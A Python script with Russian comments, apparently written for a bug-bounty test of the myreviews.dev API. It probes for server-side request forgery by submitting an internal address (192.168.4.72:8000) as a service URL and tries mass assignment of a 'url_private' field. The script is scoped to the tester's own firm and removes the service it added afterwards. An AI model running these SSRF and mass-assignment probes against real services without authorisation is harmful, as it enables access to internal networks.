#!/usr/bin/env python3
# step20_add_service.py — Шаг 20: SSRF через firm/add-service?url= (парсер площадки).
#
# Контракт (статика):
#   POST firm/add-service?id=<firm_id>   {"service": <int>, "url": "<ссылка на профиль>"}
# Ответ (firm/view.services[<service>].url): url_private, login, status, count, date_parse
#   -> сервер СОХРАНЯЕТ url и ПАРСИТ его (url_private/status/date_parse) => исходящий запрос.
#
# Архитектура URL в объекте услуги:
#   url          — ссылка, которую видит владелец (публичная страница профиля)
#   url_private  — внутренний/приватный адрес, который использует парсер (может быть null)
# Если парсер доверяет url_private из нашего объекта — значит его можно и задать.
#
# План (только СВОЯ фирма ACC1 96978, ничего чужого):
#   A0 профиль фирмы: какие services уже есть, есть ли url/url_private (baseline)
#   A1 POST add-service?url=http://192.168.4.72:8000/ (service=1) -> 200/ошибка?
#   A2 firm/view: сохранился ли url, что в url_private/status/date_parse -> есть ли признак исходящего запроса
#   A3 перебор форм тела: {url_private:...}, form-urlencoded url_private (проверка mass assignment)
#   A4 удалить услугу обратно (delete-service) — откат
#
# Критерий: находка только при ЗАЩИЩЁННОМ последствии (в ответе данные внутреннего сервиса),
# blind-достижимость/тайминг не считается (раздел 4).
#
# Usage: python3 _tools/step20_add_service.py

import json
import os
import time

import requests

API = os.environ.get("API_BASE", "https://myreviews.dev/v1")
BB = os.environ.get("BB_HEADER", "X-Bug-Bounty: Al_x_Pv")
OUT = "_session/_tmp/step20_add_service.txt"
FIRM = 96978
SSRF_TARGET = "http://192.168.4.72:8000/"

_l = None


def log(*a):
    s = " ".join(str(x) for x in a) if a else ""
    print(s)
    if _l:
        _l.write(s + "\n")
        _l.flush()


def load_env(path=".env"):
    for raw in open(path, encoding="utf-8"):
        s = raw.strip()
        if not s or s.startswith("#") or "=" not in s:
            continue
        k, v = s.split("=", 1)
        k = k.strip()
        if not k.replace("_", "").isalnum():
            continue
        v = v.strip()
        if len(v) >= 2 and v[0] == v[-1] and v[0] in ('"', "'"):
            v = v[1:-1]
        os.environ.setdefault(k, v)


S = requests.Session()
S.headers.update({"X-Bug-Bounty": BB, "Accept": "application/json"})


def services_of(token):
    r = S.get(f"{API}/firm/view?id={FIRM}", headers={"Authorization": f"Bearer {token}"}, timeout=45)
    time.sleep(3)
    try:
        d = (r.json() or {}).get("data") or {}
    except Exception:
        return r.status_code, None, r.text[:300]
    return r.status_code, d.get("services"), ""


def dump_services(svcs):
    if not svcs:
        log("    services: пусто/None")
        return
    for k, v in (svcs.items() if isinstance(svcs, dict) else []):
        if not isinstance(v, dict):
            continue
        keys = ["id", "service_id", "url", "url_private", "login", "status",
                "status_answer_request", "count", "date_parse", "date_create"]
        log(f"    services[{k}]: " + ", ".join(f"{x}={v.get(x)!r}" for x in keys if x in v))


def main():
    global _l
    os.makedirs("_session/_tmp", exist_ok=True)
    _l = open(OUT, "w", encoding="utf-8")
    load_env()
    T1 = os.environ["MR_ACC1_JWT"]
    H = {"Authorization": f"Bearer {T1}"}

    log("=== STEP20: SSRF через firm/add-service?url= ===")
    log("время:", time.strftime("%Y-%m-%dT%H:%M:%S%z"))
    log(f"фирма: {FIRM} (своя, ACC1) | цель: {SSRF_TARGET}")
    log("")

    log("### A0 baseline: услуги до изменения")
    st, svcs, err = services_of(T1)
    log(f"  http={st} {err}")
    dump_services(svcs)
    baseline_keys = set(svcs.keys()) if isinstance(svcs, dict) else set()
    log("")

    log("### A1 POST add-service?url=<цель> (service=1), тело JSON {service,url}")
    r = S.post(f"{API}/firm/add-service", params={"id": FIRM}, headers=H,
               json={"service": 1, "url": SSRF_TARGET}, timeout=60)
    log(f"  http={r.status_code} {r.text[:400]}")
    time.sleep(3)
    log("")

    log("### A2 firm/view: что сохранилось и что сервер сделал с URL")
    st, svcs, err = services_of(T1)
    log(f"  http={st}")
    dump_services(svcs)
    log("")

    log("### A3 попытка задать url_private (mass assignment) — JSON")
    r = S.post(f"{API}/firm/add-service", params={"id": FIRM}, headers=H,
               json={"service": 1, "url": SSRF_TARGET, "url_private": SSRF_TARGET}, timeout=60)
    log(f"  http={r.status_code} {r.text[:300]}")
    time.sleep(3)
    st, svcs, err = services_of(T1)
    dump_services(svcs)
    log("")

    log("### A3b то же через form-urlencoded")
    r = S.post(f"{API}/firm/add-service", params={"id": FIRM}, headers=H,
               data={"service": 1, "url": SSRF_TARGET, "url_private": SSRF_TARGET}, timeout=60)
    log(f"  http={r.status_code} {r.text[:300]}")
    time.sleep(3)
    st, svcs, err = services_of(T1)
    dump_services(svcs)
    log("")

    log("### A4 откат: delete-service?service=1 (только если создали новую)")
    if isinstance(svcs, dict) and "1" in svcs and "1" not in baseline_keys:
        r = S.post(f"{API}/firm/delete-service", params={"id": FIRM}, headers=H,
                   json={"service": 1}, timeout=60)
        log(f"  http={r.status_code} {r.text[:300]}")
        time.sleep(3)
    else:
        log("  услуги '1' не было в baseline — откат не нужен, проверяю состояние")
    st, svcs, err = services_of(T1)
    dump_services(svcs)

    log("")
    log("=== критерий: находка только при данных внутреннего сервиса в ответе ===")
    _l.close()


if __name__ == "__main__":
    main()
